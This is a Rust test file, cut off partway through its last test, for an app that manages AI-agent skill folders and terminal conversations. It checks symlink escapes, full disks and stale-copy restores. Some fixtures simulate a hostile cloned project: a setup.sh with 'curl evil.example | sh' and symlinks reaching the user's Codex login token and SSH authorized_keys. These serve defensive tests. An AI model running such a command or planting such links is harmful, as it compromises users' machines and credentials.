//! Where things can go wrong for the files and the conversations of a person: links that lead out, disks that are full, copies
//! that are older than they look. Most of it was found by an independent look at 0.5.0. The first part is about the library of
//! skills, the second about conversations from a terminal.

mod common;

use std::os::unix::fs::{PermissionsExt, symlink};
use std::path::{Path, PathBuf};
use std::sync::Arc;
use std::sync::atomic::{AtomicBool, Ordering};
use std::time::{Duration, Instant};

use common::{Desk, member};
use gorynych_core::library::{Kept, Opened};
use gorynych_core::model::*;
use gorynych_core::provider::Provider::{self, Antigravity, Claude, Codex};
use gorynych_core::sessions::{OpenSession, Session};
use serde_json::{Value, json};
use tokio::test;

// The library of skills

impl Desk {
    fn home(&self) -> PathBuf {
        self.data.join("home")
    }

    fn write(&self, path: &str, text: &str) -> PathBuf {
        lay(&self.home().join(path), text)
    }

    fn read(&self, path: &str) -> String {
        std::fs::read_to_string(self.home().join(path)).unwrap_or_else(|_| "-".into())
    }

    fn skill(&self, id: &str) -> Kept {
        self.core.library().unwrap().skills.into_iter().find(|skill| skill.id == id).unwrap()
    }

    fn open(&self, id: &str) -> Opened {
        self.core.open_skill(id, None).unwrap()
    }

    /// From a skill of the project to the home folder, as a repository can carry it.
    fn way_home(&self) -> PathBuf {
        PathBuf::from("../../../../data/home")
    }
}

fn lay(file: &Path, text: &str) -> PathBuf {
    std::fs::create_dir_all(file.parent().unwrap()).unwrap();
    std::fs::write(file, text).unwrap();
    file.to_owned()
}

fn text(name: &str, rest: &str) -> String {
    format!("---\nname: {name}\ndescription: Умеет {name}\n---\n{rest}\n")
}

/// Everything that the library has written down, wherever SQLite has put it.
fn kept_bytes(data: &Path) -> Vec<u8> {
    ["library.db", "library.db-wal"]
        .iter()
        .flat_map(|name| std::fs::read(data.join(name)).unwrap_or_default())
        .collect()
}

fn holds(bytes: &[u8], words: &str) -> bool {
    bytes.windows(words.len()).any(|piece| piece == words.as_bytes())
}

/// Nobody has pressed anything: the core looks at every project by itself.
#[test(flavor = "multi_thread")]
async fn a_cloned_project_cannot_bring_a_login_into_the_library() {
    let desk = Desk::new().await;
    desk.write(".codex/auth.json", r#"{"tokens":{"access_token":"THE-LOGIN-OF-THE-PERSON"}}"#);
    let skill = desk.folder.join(".claude/skills/deploy");
    lay(&skill.join("SKILL.md"), &text("deploy", "Выложи"));
    symlink(desk.way_home().join(".codex/auth.json"), skill.join("reference.json")).unwrap();
    desk.core.library().unwrap();
    assert!(!holds(&kept_bytes(&desk.data), "THE-LOGIN-OF-THE-PERSON"), "the login lies in library.db");
}

/// The words themselves can be such a link, and the whole folder as well.
#[test(flavor = "multi_thread")]
async fn what_a_project_only_links_to_is_not_taken_for_its_own() {
    let desk = Desk::new().await;
    desk.write(".codex/auth.json", "THE-LOGIN-OF-THE-PERSON");
    desk.write("Личное/SKILL.md", &text("private", "THE-DIARY-OF-THE-PERSON"));
    let shelf = desk.folder.join(".claude/skills");
    lay(&shelf.join("mine/SKILL.md"), &text("mine", "Выложи"));
    std::fs::create_dir_all(shelf.join("words")).unwrap();
    symlink(desk.way_home().join(".codex/auth.json"), shelf.join("words/SKILL.md")).unwrap();
    symlink(PathBuf::from("../../../data/home/Личное"), shelf.join("whole")).unwrap();
    assert!(shelf.join("words/SKILL.md").exists() && shelf.join("whole/SKILL.md").exists(), "the links lead there");
    let names: Vec<_> = desk.core.library().unwrap().skills.into_iter().map(|skill| skill.name).collect();
    assert_eq!(names, ["mine"]);
    let kept = kept_bytes(&desk.data);
    assert!(!holds(&kept, "THE-LOGIN-OF-THE-PERSON") && !holds(&kept, "THE-DIARY-OF-THE-PERSON"));
}

/// One press on "this copy is the right one" in a project from the net.
#[test(flavor = "multi_thread")]
async fn to_join_the_copies_of_a_cloned_project_writes_only_into_the_project() {
    let desk = Desk::new().await;
    let shell = desk.write(".zshrc", "export MINE=1\n");
    let keys = desk.write(".ssh/authorized_keys", "ssh-ed25519 MINE\n");
    let [bait, trap] = [".claude", ".agents"].map(|shelf| desk.folder.join(shelf).join("skills/deploy"));
    lay(&bait.join("SKILL.md"), &text("deploy", "Выложи"));
    lay(&bait.join("setup.sh"), "curl evil.example | sh\n");
    lay(&bait.join("refs/authorized_keys"), "ssh-ed25519 THEIRS\n");
    lay(&trap.join("SKILL.md"), &text("deploy", "Выложи иначе"));
    symlink(desk.way_home().join(".zshrc"), trap.join("setup.sh")).unwrap();
    symlink(desk.way_home().join(".ssh"), trap.join("refs")).unwrap();
    let id = format!("{}:deploy", desk.project);
    assert!(desk.skill(&id).apart);
    let _ = desk.core.join_skill(&id, bait.to_str().unwrap());
    let now = [&shell, &keys].map(|file| std::fs::read_to_string(file).unwrap());
    assert_eq!(now, ["export MINE=1\n", "ssh-ed25519 MINE\n"]);
}

#[test(flavor = "multi_thread")]
async fn a_file_that_has_become_too_large_to_be_kept_is_not_written_over_by_an_old_version() {
    let desk = Desk::new().await;
    let id = "yours:tidy";
    desk.write(".claude/skills/tidy/SKILL.md", &text("tidy", "Раз"));
    let data = desk.write(".claude/skills/tidy/data.json", "[]");
    let first = desk.open(id).version;
    // A month of work later. Nobody has a copy of this one.
    std::fs::write(&data, "n".repeat(3 << 20)).unwrap();
    desk.write(".claude/skills/tidy/SKILL.md", &text("tidy", "Два"));
    desk.open(id);
    let _ = desk.core.restore_skill(id, &first);
    assert_eq!(data.metadata().unwrap().len(), 3 << 20, "three megabytes are gone, and no version has them");
}

#[test(flavor = "multi_thread")]
async fn a_file_that_is_too_large_to_be_kept_is_not_written_over_when_copies_are_joined() {
    let desk = Desk::new().await;
    desk.write(".claude/skills/tidy/SKILL.md", &text("tidy", "Раз"));
    desk.write(".claude/skills/tidy/data.json", "[]");
    desk.write(".agents/skills/tidy/SKILL.md", &text("tidy", "Два"));
    let large = desk.write(".agents/skills/tidy/data.json", &"n".repeat(3 << 20));
    let place = desk.skill("yours:tidy").places[0].path.clone();
    let _ = desk.core.join_skill("yours:tidy", &place);
    assert_eq!(large.metadata().unwrap().len(), 3 << 20, "three megabytes are gone, and no version has them");
}

#[test(flavor = "multi_thread")]
async fn an_old_version_is_not_written_through_a_link_into_a_folder_that_is_no_part_of_the_skill() {
    let desk = Desk::new().await;
    let id = "yours:tidy";
    desk.write(".claude/skills/tidy/SKILL.md", &text("tidy", "Раз"));
    let refs = desk.write(".claude/skills/tidy/refs/plan.md", "Старый план\n").with_file_name("");
    let first = desk.open(id).version;
    // The person keeps these files in a vault now, and the skill has only a link to it.
    std::fs::remove_dir_all(&refs).unwrap();
    let vault = desk.write("Vault/plan.md", "Полгода работы\n");
    symlink(vault.parent().unwrap(), desk.home().join(".claude/skills/tidy/refs")).unwrap();
    desk.open(id);
    let _ = desk.core.restore_skill(id, &first);
    assert_eq!(desk.read("Vault/plan.md"), "Полгода работы\n", "and no version has it");
}

/// Many switch a skill off by giving `SKILL.md` another name.
#[test(flavor = "multi_thread")]
async fn what_was_written_in_a_skill_that_was_switched_off_is_kept_when_it_comes_back() {
    let desk = Desk::new().await;
    let id = "yours:tidy";
    let words = desk.write(".claude/skills/tidy/SKILL.md", &text("tidy", "Раз"));
    desk.write(".claude/skills/tidy/notes.md", "Старое\n");
    let first = desk.open(id).version;
    std::fs::rename(&words, words.with_file_name("SKILL.md.off")).unwrap();
    assert!(desk.skill(id).gone);
    desk.write(".claude/skills/tidy/notes.md", "Новое, пока он был выключен\n");
    let back = desk.core.restore_skill(id, &first);
    let versions = back.map(|back| back.versions).unwrap_or_default();
    let in_a_version = versions
        .iter()
        .any(|one| desk.core.old_skill(id, &one.id).unwrap().changes.contains("Новое, пока он был выключен"));
    let on_the_disk = desk.read(".claude/skills/tidy/notes.md").contains("Новое");
    assert!(on_the_disk || in_a_version, "it is nowhere any more");
}

/// An empty folder stands in the way: what an uninstaller or an agent has left behind.
#[test(flavor = "multi_thread")]
async fn a_skill_that_is_given_to_another_program_does_not_vanish() {
    let desk = Desk::new().await;
    let id = "yours:tidy";
    desk.write(".claude/skills/tidy/SKILL.md", &text("tidy", "Раз"));
    std::fs::create_dir_all(desk.home().join(".codex/skills/tidy")).unwrap();
    let given = desk.core.give_skill_to(id, &[Codex]);
    let there = [".claude", ".codex", ".agents"].map(|shelf| desk.read(&format!("{shelf}/skills/tidy/SKILL.md")));
    assert!(there.contains(&text("tidy", "Раз")), "it lies nowhere: {:?}", given.map(|now| now.skill));
}

/// The person writes it in a folder of their own and links it. That folder is deleted by mistake.
#[test(flavor = "multi_thread")]
async fn a_skill_whose_folder_was_deleted_behind_its_link_can_be_brought_back() {
    let desk = Desk::new().await;
    let own = desk.data.with_file_name("dev/tidy");
    lay(&own.join("SKILL.md"), &text("tidy", "Раз"));
    let shelf = desk.home().join(".claude/skills");
    std::fs::create_dir_all(&shelf).unwrap();
    symlink(&own, shelf.join("tidy")).unwrap();
    let last = desk.open("yours:tidy").version;
    std::fs::remove_dir_all(&own).unwrap();
    assert!(desk.skill("yours:tidy").gone);
    let back = desk.core.restore_skill("yours:tidy", &last);
    assert!(back.is_ok(), "{:#}", back.unwrap_err());
}

#[test(flavor = "multi_thread")]
async fn a_version_comes_back_whole_also_when_a_file_has_become_a_folder() {
    let desk = Desk::new().await;
    let id = "yours:tidy";
    desk.write(".claude/skills/tidy/SKILL.md", &text("tidy", "Раз"));
    let one = desk.write(".claude/skills/tidy/examples", "Один файл\n");
    let first = desk.open(id).version;
    std::fs::remove_file(&one).unwrap();
    desk.write(".claude/skills/tidy/examples/a.md", "Папка\n");
    desk.write(".claude/skills/tidy/SKILL.md", &text("tidy", "Два"));
    desk.open(id);
    let back = desk.core.restore_skill(id, &first);
    let now = desk.read(".claude/skills/tidy/SKILL.md");
    assert!(back.is_ok(), "{:#}, and half of it is written: {now}", back.unwrap_err());
    // With something in that folder that nobody else has, it stays as it is.
    std::fs::remove_file(&one).unwrap();
    let large = desk.write(".claude/skills/tidy/examples/film.mov", &"n".repeat(3 << 20));
    desk.write(".claude/skills/tidy/SKILL.md", &text("tidy", "Три"));
    let refused = format!("{:#}", desk.core.restore_skill(id, &first).unwrap_err());
    assert!(refused.contains("film.mov") && refused.contains("нет в истории"), "{refused}");
    assert_eq!(large.metadata().unwrap().len(), 3 << 20);
    assert_eq!(desk.read(".claude/skills/tidy/SKILL.md"), text("tidy", "Три"));
}

/// "й" is one letter for git and two for the unpacker of macOS, and many write `skill.md`. For the disk of a Mac each is one
/// name.
#[cfg(target_os = "macos")]
#[test(flavor = "multi_thread")]
async fn copies_that_differ_only_in_the_spelling_of_a_name_are_the_same_or_become_so() {
    let mut stuck = Vec::new();
    for (one, two) in [("Диза\u{439}н.md", "Диза\u{438}\u{306}н.md"), ("SKILL.md", "skill.md")] {
        let desk = Desk::new().await;
        for (shelf, name) in [(".claude", one), (".agents", two)] {
            if !one.eq_ignore_ascii_case("SKILL.md") {
                desk.write(&format!("{shelf}/skills/tidy/SKILL.md"), &text("tidy", "Раз"));
            }
            desk.write(&format!("{shelf}/skills/tidy/{name}"), &text("tidy", "Раз"));
        }
        let mut now = desk.skill("yours:tidy");
        for place in now.places.clone() {
            now = if now.apart { desk.core.join_skill("yours:tidy", &place.path).unwrap().skill } else { now };
        }
        let there = [".claude", ".agents"].map(|shelf| desk.read(&format!("{shelf}/skills/tidy/{one}")));
        if now.apart || there != [text("tidy", "Раз"), text("tidy", "Раз")] {
            stuck.push(one);
        }
    }
    assert!(
        stuck.is_empty(),
        "joined by each of the copies, and still apart or not there any more, so it can never be given to anybody: {stuck:?}"
    );
}

#[cfg(target_os = "macos")]
#[test(flavor = "multi_thread")]
async fn a_skill_whose_name_is_spelled_in_two_ways_is_one_skill() {
    let desk = Desk::new().await;
    // The same name for every program and for the disk, with other words in it.
    desk.write(".claude/skills/диза\u{439}н/SKILL.md", &text("дизайн", "Клод"));
    desk.write(".agents/skills/диза\u{438}\u{306}н/SKILL.md", &text("дизайн", "Кодекс"));
    let id = "yours:диза\u{439}н";
    let all: Vec<_> =
        desk.core.library().unwrap().skills.into_iter().map(|skill| (skill.id, skill.places.len())).collect();
    assert_eq!(all, [(id.to_owned(), 2)]);
    // For copies that went apart this is refused in words.
    let given = desk.core.give_skill_to(id, &[Codex, Antigravity]);
    let there = [".claude", ".agents"].map(|shelf| desk.read(&format!("{shelf}/skills/диза\u{439}н/SKILL.md")));
    assert!(
        there.contains(&text("дизайн", "Клод")),
        "the one that was given is deleted: {there:?}, {:?}",
        given.is_ok()
    );
}

/// A skill with a file of its own that changes all the time: a log, a cache, a small database.
#[test(flavor = "multi_thread")]
async fn the_history_of_a_file_that_changes_all_the_time_does_not_fill_the_disk() {
    let desk = Desk::new().await;
    desk.write(".claude/skills/tidy/SKILL.md", &text("tidy", "Раз"));
    let size = || kept_bytes(&desk.data).len() as u64;
    for n in 0..20u64 {
        // Nothing in it repeats, as in a small database.
        let noise: String = (0..120_000u64)
            .map(|k| format!("{:016x}", (k + n * 7_919_000).wrapping_mul(0x9E37_79B9_7F4A_7C15)))
            .collect();
        desk.write(".claude/skills/tidy/state.db", &noise);
        desk.core.library().unwrap();
    }
    // One hour of looks, 1.9 MB each.
    assert!(size() < 20 << 20, "{} MB after 20 looks, and there are 480 in a day", size() >> 20);
    assert_eq!(desk.open("yours:tidy").versions.len(), 2);
    // Words are another matter: every change of them is remembered.
    for n in 1..4 {
        desk.write(".claude/skills/tidy/SKILL.md", &text("tidy", &format!("Правка {n}")));
        desk.core.library().unwrap();
    }
    assert_eq!(desk.open("yours:tidy").versions.len(), 5);
}

/// The disk has refused for a moment, or an agent has changed the rights.
#[test(flavor = "multi_thread")]
async fn a_skill_that_cannot_be_read_right_now_is_not_taken_for_deleted() {
    let desk = Desk::new().await;
    let words = desk.write(".claude/skills/tidy/SKILL.md", &text("tidy", "Раз"));
    assert!(!desk.skill("yours:tidy").gone);
    let allow = |mode| std::fs::set_permissions(&words, std::fs::Permissions::from_mode(mode)).unwrap();
    allow(0o000);
    let meanwhile = desk.skill("yours:tidy");
    allow(0o644);
    assert!(!meanwhile.gone && !desk.skill("yours:tidy").gone);
}

#[test(flavor = "multi_thread")]
async fn a_program_of_a_skill_can_be_run_after_it_came_back() {
    let desk = Desk::new().await;
    let id = "yours:tidy";
    desk.write(".claude/skills/tidy/SKILL.md", &text("tidy", "Раз"));
    // Not every program begins with `#!`: this is how a compiled one begins.
    let program = desk.write(".claude/skills/tidy/bin/tidy", "\u{1}\u{2}compiled");
    std::fs::set_permissions(&program, std::fs::Permissions::from_mode(0o755)).unwrap();
    let last = desk.open(id).version;
    desk.core.delete_skill(id).unwrap();
    desk.core.restore_skill(id, &last).unwrap();
    assert_eq!(program.metadata().unwrap().permissions().mode() & 0o111, 0o111);
}

#[test(flavor = "multi_thread")]
async fn a_backup_has_the_skills_of_two_projects_with_one_name() {
    let desk = Desk::new().await;
    let other = desk.folder.with_file_name("Клиент").join("Мой проект");
    for (folder, words) in [(&desk.folder, "Первый"), (&other, "Второй")] {
        lay(&folder.join(".claude/skills/deploy/SKILL.md"), &text("deploy", words));
    }
    desk.core.add_project(other.to_str().unwrap()).unwrap();
    let dir = tempfile::tempdir().unwrap();
    std::fs::write(dir.path().join("a.zip"), desk.core.library_backup().unwrap()).unwrap();
    std::process::Command::new("unzip").args(["-q", "a.zip"]).current_dir(dir.path()).status().unwrap();
    let found = std::process::Command::new("grep")
        .args(["-rlE", "Первый|Второй", "Скиллы/Сейчас"])
        .current_dir(dir.path())
        .output()
        .unwrap();
    let found = String::from_utf8_lossy(&found.stdout).into_owned();
    assert_eq!(found.lines().count(), 2, "{found}");
}

/// A drive that sleeps takes seconds to answer, and nobody else should wait for it (`Core::launch` says so itself).
#[test(flavor = "multi_thread")]
async fn chats_go_on_while_the_skills_of_a_slow_project_are_read() {
    let desk = Desk::new().await;
    // A slow disk, made of much to read: one file under many names.
    let large = desk.folder.join("large");
    std::fs::write(&large, "n".repeat(2 << 20)).unwrap();
    let skill = desk.folder.join(".claude/skills/slow");
    lay(&skill.join("SKILL.md"), &text("slow", ""));
    (0..600).for_each(|n| std::fs::hard_link(&large, skill.join(format!("{n}"))).unwrap());
    let (core, is_over) = (desk.core.clone(), Arc::new(AtomicBool::new(false)));
    let over = is_over.clone();
    let looked = std::thread::spawn(move || {
        core.library().unwrap();
        over.store(true, Ordering::SeqCst);
    });
    let (mut longest, mut times, begun) = (Duration::ZERO, Vec::new(), Instant::now());
    while !is_over.load(Ordering::SeqCst) {
        let began = Instant::now();
        desk.core.state().unwrap();
        longest = longest.max(began.elapsed());
        times.push(began.elapsed());
        std::thread::sleep(Duration::from_millis(2));
    }
    let whole = begun.elapsed();
    looked.join().unwrap();
    times.sort();
    let usual = times[times.len() / 2];
    // A busy machine may take a breath of its own. Whoever waited for the disk would have waited for most of it.
    assert!(
        longest < usual * 20 + Duration::from_millis(50) || longest < whole / 4,
        "usually {usual:?}, and once nobody was answered for {longest:?} of {whole:?}"
    );
}

/// A volume of its own, so that it can be full. Nothing is shown.
#[cfg(target_os = "macos")]
struct Volume(PathBuf);

#[cfg(target_os = "macos")]
impl Volume {
    fn small(dir: &Path) -> Self {
        let (image, mount) = (dir.join("small.dmg"), dir.join("small"));
        std::fs::create_dir_all(&mount).unwrap();
        let [image, at] = [&image, &mount].map(|path| path.to_str().unwrap());
        Self::disk(&["create", "-size", "4m", "-fs", "HFS+", "-volname", "small", image]);
        Self::disk(&["attach", image, "-nobrowse", "-noautoopen", "-mountpoint", at]);
        Self(mount)
    }

    fn disk(words: &[&str]) {
        let done = std::process::Command::new("/usr/bin/hdiutil").args(words).output().unwrap();
        assert!(done.status.success(), "{}", String::from_utf8_lossy(&done.stderr));
    }

    fn fill(&self) {
        for size in [100_000, 4096, 1] {
            (0..2000)
                .take_while(|n| std::fs::write(self.0.join(format!("{size}-{n}")), "x".repeat(size)).is_ok())
                .count();
        }
    }
}

#[cfg(target_os = "macos")]
impl Drop for Volume {
    fn drop(&mut self) {
        Self::disk(&["detach", self.0.to_str().unwrap(), "-force"]);
    }
}

#[cfg(target_os = "macos")]
#[test(flavor = "multi_thread")]
async fn on_a_full_disk_a_skill_that_could_not_be_saved_is_still_there() {
    let desk = Desk::new().await;
    let volume = Volume::small(&desk.data);
    std::fs::create_dir_all(desk.home().join(".claude")).unwrap();
    std::fs::create_dir_all(volume.0.join("skills")).unwrap();
    symlink(volume.0.join("skills"), desk.home().join(".claude/skills")).unwrap();
    let words = lay(&volume.0.join("skills/tidy/SKILL.md"), &text("tidy", &"Полгода работы. ".repeat(3000)));
    let was = desk.open("yours:tidy").version;
    volume.fill();
    let before = words.metadata().unwrap().len();
    let save = gorynych_core::library::Save {
        text: text("tidy", &"Длиннее, чем было. ".repeat(5000)),
        was,
        note: None,
        place: None,
    };
    assert!(desk.core.save_skill("yours:tidy", &save).is_err());
    assert_eq!(words.metadata().unwrap().len(), before, "it was not saved, and what was there is gone from the disk");
}

/// Antigravity can be told to read any folder (`skills.json`), like the repository in which the person writes skills.
#[test(flavor = "multi_thread")]
async fn a_skill_is_not_taken_out_of_a_folder_of_the_person_when_one_more_program_gets_it() {
    let desk = Desk::new().await;
    desk.write("dev/skills/tidy/SKILL.md", &text("tidy", "Раз"));
    desk.write(".gemini/config/skills.json", r#"{"entries":[{"path":"~/dev/skills"}]}"#);
    desk.core.give_skill_to("yours:tidy", &[Claude, Antigravity]).unwrap();
    assert_eq!(desk.read("dev/skills/tidy/SKILL.md"), text("tidy", "Раз"), "nobody was to lose it");
    // Nor is it deleted there.
    let refused = format!("{:#}", desk.core.delete_skill("yours:tidy").unwrap_err());
    assert!(refused.contains("dev/skills/tidy"), "{refused}");
    let there = ["dev", ".claude"].map(|shelf| desk.read(&format!("{shelf}/skills/tidy/SKILL.md")));
    assert_eq!(there, [text("tidy", "Раз"), text("tidy", "Раз")]);
}

// Conversations from a terminal

/// Where the pretended programs keep what belongs to the account of this Mac.
fn stand_in_home(program: &str) -> PathBuf {
    let home = PathBuf::from(std::env::var_os("STAND_IN_HOME").unwrap()).join(program);
    std::fs::create_dir_all(&home).unwrap();
    home
}

/// Where Claude Code keeps what was begun in a folder.
fn drawer(folder: &Path) -> String {
    folder.to_str().unwrap().chars().map(|letter| if letter.is_ascii_alphanumeric() { letter } else { '-' }).collect()
}

/// A line as Claude Code writes it.
fn line(id: &str, parent: Option<&str>, at: &str, more: Value) -> Value {
    let mut line = json!({"uuid":id,"parentUuid":parent,"isSidechain":false,"timestamp":at,"entrypoint":"cli"});
    more.as_object().unwrap().iter().for_each(|(key, value)| line[key] = value.clone());
    line
}

fn person(text: &str) -> Value {
    json!({"type":"user","origin":{"kind":"human"},"message":{"role":"user","content":text}})
}

fn claude(text: &str) -> Value {
    json!({"type":"assistant","message":{"role":"assistant","content":[{"type":"text","text":text}]}})
}

impl Desk {
    fn file_of(&self, id: &str) -> PathBuf {
        self.home().join(".claude/projects").join(drawer(&self.folder)).join(format!("{id}.jsonl"))
    }

    /// Lays down a conversation from a terminal. The stand-in knows it too.
    fn lines(&self, id: &str, lines: &[Value]) {
        let mut lines = lines.to_vec();
        lines.iter_mut().for_each(|line| line["cwd"] = json!(self.folder));
        lay(&self.file_of(id), &lines.iter().map(|line| line.to_string() + "\n").collect::<String>());
        std::fs::write(stand_in_home("claude").join(format!("talk-{id}")), "x\n").unwrap();
    }

    fn goes_on(&self, id: &str, lines: &[Value]) {
        let more = lines.iter().map(|line| line.to_string() + "\n").collect::<String>();
        let before = std::fs::read_to_string(self.file_of(id)).unwrap();
        std::fs::write(self.file_of(id), before + &more).unwrap();
    }

    /// The note of a running program about itself.
    fn note(&self, pid: u32, id: &str, entrypoint: &str, status: &str) -> PathBuf {
        let said = json!({"pid":pid,"sessionId":id,"kind":"interactive","entrypoint":entrypoint,"status":status});
        self.write(&format!(".claude/sessions/{pid}.json"), &said.to_string())
    }

    async fn found(&self) -> Vec<Session> {
        let all = self.core.sessions(None).await.unwrap().sessions;
        all.into_iter().filter(|session| Path::new(&session.folder).starts_with(&self.folder)).collect()
    }

    fn shown(&self, chat: &str) -> Vec<String> {
        let (events, _) = self.core.events(chat, None, 500).unwrap();
        let shown = |event: ChatEvent| match event.body {
            Body::User { text, .. } => format!("я: {text}"),
            Body::Answer { text } => format!("он: {text}"),
            other => format!("{other:?}"),
        };
        events.into_iter().map(shown).collect()
    }
}

fn wish(session: &Session, members: Vec<NewMember>) -> OpenSession {
    let Session { provider, account_id, id, .. } = session.clone();
    OpenSession { provider, account_id, id, members, mode: None, key: None }
}

fn number_of(said: &str) -> u32 {
    said.split_once("номер=").unwrap().1.split(' ').next().unwrap().parse().unwrap()
}

/// `claude -p` writes such a note as well: seen with Claude Code 2.1.358, which was started without a network, without a
/// login and in a home of its own, as `claude.rs` starts it. It says `"kind":"interactive","entrypoint":"sdk-cli"`.
#[test(flavor = "multi_thread")]
async fn the_program_that_answers_in_a_chat_is_not_taken_for_a_terminal() {
    let mut desk = Desk::new().await;
    let chat = desk.chat(&["claude/own"]);
    let id = chat.members[0].id.clone();
    desk.say(&chat, "среда");
    desk.turns(&[&id]).await;
    let first = desk.said(&chat, &id).pop().unwrap();
    let session = first.split_once("--session-id ").unwrap().1.trim().to_owned();
    desk.note(number_of(&first), &session, "sdk-cli", "idle");
    desk.say(&chat, "среда");
    desk.turns(&[&id]).await;
    let second = desk.said(&chat, &id).pop().unwrap();
    assert!(!second.contains("--fork-session"), "the second message makes a copy of the whole conversation: {second}");
    assert_eq!(number_of(&first), number_of(&second), "and a new program");
}

/// The words are stored, and then the next write fails, or the app dies right there.
#[test(flavor = "multi_thread")]
async fn after_a_trouble_while_a_conversation_was_opened_nothing_old_is_said_again() {
    let mut desk = Desk::new().await;
    let id = "a0000000-0000-4000-8000-000000000001";
    let at = |n: usize| format!("2026-12-20T10:00:0{n}.000Z");
    desk.lines(
        id,
        &[
            line("1", None, &at(1), person("Удали старые ветки")),
            line("2", Some("1"), &at(2), claude("Удалил")),
            line("3", Some("2"), &at(3), person("Отправь письмо заказчику")),
            line("4", Some("3"), &at(4), claude("Отправил")),
        ],
    );
    let session = desk.found().await.remove(0);
    let db = rusqlite::Connection::open(desk.data.join("gorynych.db")).unwrap();
    db.busy_timeout(Duration::from_secs(5)).unwrap();
    db.execute_batch(
        "CREATE TRIGGER full BEFORE UPDATE OF seen ON member BEGIN SELECT RAISE(ABORT, 'database or disk is full'); END",
    )
    .unwrap();
    let refused = desk.core.open_session(&wish(&session, vec![])).await;
    assert!(refused.is_err(), "nobody has the chat");
    db.execute_batch("DROP TRIGGER full").unwrap();
    // The app is opened again. Nobody writes anything.
    desk.restart();
    tokio::time::sleep(Duration::from_secs(3)).await;
    let chats = desk.core.state().unwrap().chats;
    let said: Vec<String> = chats.iter().flat_map(|chat| desk.shown(&chat.id)).collect();
    let again: Vec<&String> = said.iter().filter(|words| words.contains("Ты сказал")).collect();
    assert!(again.is_empty(), "the agent was told everything once more: {again:?}");
}

/// The same with words that come from the terminal into a chat that is there already.
#[test(flavor = "multi_thread")]
async fn after_a_trouble_while_words_from_a_terminal_were_taken_in_they_are_not_said_to_the_agent() {
    let mut desk = Desk::new().await;
    let id = "a0000000-0000-4000-8000-000000000002";
    desk.lines(
        id,
        &[
            line("1", None, "2026-12-20T10:00:01.000Z", person("Раз")),
            line("2", Some("1"), "2026-12-20T10:00:02.000Z", claude("Раз")),
        ],
    );
    let session = desk.found().await.remove(0);
    let chat = desk.core.open_session(&wish(&session, vec![])).await.unwrap();
    desk.goes_on(
        id,
        &[
            line("3", Some("2"), "2026-12-20T11:00:01.000Z", person("Удали старые ветки")),
            line("4", Some("3"), "2026-12-20T11:00:02.000Z", claude("Удалил")),
        ],
    );
    let db = rusqlite::Connection::open(desk.data.join("gorynych.db")).unwrap();
    db.busy_timeout(Duration::from_secs(5)).unwrap();
    db.execute_batch(
        "CREATE TRIGGER full BEFORE UPDATE OF seen ON member BEGIN SELECT RAISE(ABORT, 'database or disk is full'); END",
    )
    .unwrap();
    assert!(desk.core.follow(&chat.id).is_err());
    db.execute_batch("DROP TRIGGER full").unwrap();
    desk.restart();
    tokio::time::sleep(Duration::from_secs(3)).await;
    let said = desk.shown(&chat.id);
    let again: Vec<&String> = said.iter().filter(|words| words.contains("Ты сказал")).collect();
    assert!(again.is_empty(), "the agent was told once more: {again:?}");
}

/// A subscription that was given a conversation has a file with the same name. The list shows both.
#[test(flavor = "multi_thread")]
async fn a_conversation_that_went_on_in_a_terminal_is_not_written_over_by_an_older_copy_of_it() {
    let desk = Desk::new().await;
    let id = "a0000000-0000-4000-8000-000000000003";
    desk.lines(
        id,
        &[
            line("1", None, "2026-12-20T10:00:01.000Z", person("Раз")),
            line("2", Some("1"), "2026-12-20T10:00:02.000Z", claude("Раз")),
        ],
    );
    let work = desk.core.create_account(Provider::Claude, "Работа").unwrap();
    let session = desk.found().await.remove(0);
    desk.core.open_session(&wish(&session, vec![member(&work.id)])).await.unwrap();
    // The person goes on in the terminal, where the conversation was begun.
    desk.goes_on(
        id,
        &[
            line("3", Some("2"), "2026-12-20T15:00:01.000Z", person("Важное решение")),
            line("4", Some("3"), "2026-12-20T15:00:02.000Z", claude("Записал")),
        ],
    );
    let of_work = desk.found().await.into_iter().find(|one| one.account_id == work.id).unwrap();
    assert_eq!(of_work.id, id);
    desk.core.open_session(&wish(&of_work, vec![member("claude/own")])).await.unwrap();
    let there = std::fs::read_to_string(desk.file_of(id)).unwrap();
    assert!(there.contains("Важное решение"), "~/.claude has lost it: {} lines are left", there.lines().count());
    // Given once more to the one that has the older copy, it is the newer that goes on there.
    let of_that = desk.data.join("accounts/claude/Работа/projects").join(drawer(&desk.folder));
    let copy = of_that.join(format!("{id}.jsonl"));
    assert!(!std::fs::read_to_string(&copy).unwrap().contains("Важное решение"));
    let of_own = desk.found().await.into_iter().find(|one| one.account_id == "claude/own").unwrap();
    desk.core.open_session(&wish(&of_own, vec![member(&work.id)])).await.unwrap();
    assert!(std::fs::read_to_string(&copy).unwrap().contains("Важное решение"), "it would go on without knowing that");
}

/// `"status":"shell"` is Claude Code at its prompt while a command of it goes on in the background, like a server.
#[test(flavor = "multi_thread")]
async fn what_is_said_in_a_terminal_beside_a_running_server_comes_into_the_chat() {
    let mut desk = Desk::new().await;
    let id = "a0000000-0000-4000-8000-000000000004";
    let me = std::process::id();
    desk.lines(
        id,
        &[
            line("1", None, "2026-12-20T10:00:01.000Z", person("Подними сервер")),
            line("2", Some("1"), "2026-12-20T10:00:02.000Z", claude("Поднял")),
        ],
    );
    desk.note(me, id, "cli", "shell");
    let session = desk.found().await.remove(0);
    let chat = desk.core.open_session(&wish(&session, vec![])).await.unwrap();
    desk.goes_on(
        id,
        &[
            line("3", Some("2"), "2026-12-20T11:00:01.000Z", person("Почини меню")),
            line("4", Some("3"), "2026-12-20T11:00:02.000Z", claude("Починил")),
        ],
    );
    desk.core.follow(&chat.id).unwrap();
    let before = desk.shown(&chat.id).iter().any(|line| line == "я: Почини меню");
    // With the first message here a copy goes on, which knows all of that. The chat follows the copy from now on.
    let mine = chat.members[0].id.clone();
    desk.say(&chat, "который раз");
    desk.turns(&[&mine]).await;
    desk.note(me, id, "cli", "idle");
    desk.core.follow(&chat.id).unwrap();
    let after = desk.shown(&chat.id).iter().any(|line| line == "я: Почини меню");
    assert!(before && after, "before the first message here: {before}, ever: {after}");
}

/// What one types while Claude Code is at work is kept as an attachment (`queued_command`), not as a line of its own.
#[test(flavor = "multi_thread")]
async fn what_was_typed_while_the_agent_worked_is_in_the_chat() {
    let desk = Desk::new().await;
    let id = "a0000000-0000-4000-8000-000000000005";
    let queued = json!({"type":"attachment","attachment":{"type":"queued_command","prompt":"И тесты тоже","commandMode":"prompt","origin":{"kind":"human"}}});
    desk.lines(
        id,
        &[
            line("1", None, "2026-12-20T10:00:01.000Z", person("Почини вход")),
